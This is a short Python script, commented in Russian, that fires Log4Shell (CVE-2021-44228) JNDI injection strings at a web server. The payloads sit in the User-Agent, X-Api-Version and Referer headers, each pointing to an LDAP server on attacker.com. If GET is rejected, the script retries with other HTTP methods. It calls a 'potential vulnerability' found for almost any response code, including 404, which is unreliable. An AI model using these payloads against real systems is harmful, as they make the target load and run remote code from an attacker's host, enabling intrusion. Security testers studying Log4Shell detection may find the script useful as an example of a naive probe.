import requests

url = "http://example.com/"

# JNDI-инъекция через заголовок User-Agent
payload = "${jndi:ldap://attacker.com:1389/Exploit}"

headers = {
    "User-Agent": payload,
    "X-Api-Version": "${jndi:ldap://attacker.com:1389/Exploit2}",
    "Referer": "${jndi:ldap://attacker.com:1389/Exploit3}"
}

response = requests.get(url, headers=headers)

if response.status_code in (200, 301, 302, 403, 404):
    print("[+] Потенциальная уязвимость CVE-2021-44228 (Log4Shell) обнаружена.")
    print(f"JNDI-инъекция отправлена в заголовках:")
    for h, v in headers.items():
        print(f"{h}: {v}")
    print(f"Код ответа сервера: {response.status_code}")
elif response.status_code == 405:
    print("[-] Метод GET не разрешён. Пробуем другие методы...")
    for method in [requests.post, requests.put, requests.options, requests.head]:
        try:
            r = method(url, headers=headers)
            print(f"    {method.__name__.upper()} -> {r.status_code}")
            if r.status_code != 405:
                print(f"[+] Метод {method.__name__.upper()} сработал. Код ответа: {r.status_code}")
                break
        except Exception as e:
            print(f"{method.__name__.upper()} -> ошибка: {e}")
else:
    print(f"[-] Уязвимость не подтверждена. Код ответа: {response.status_code}")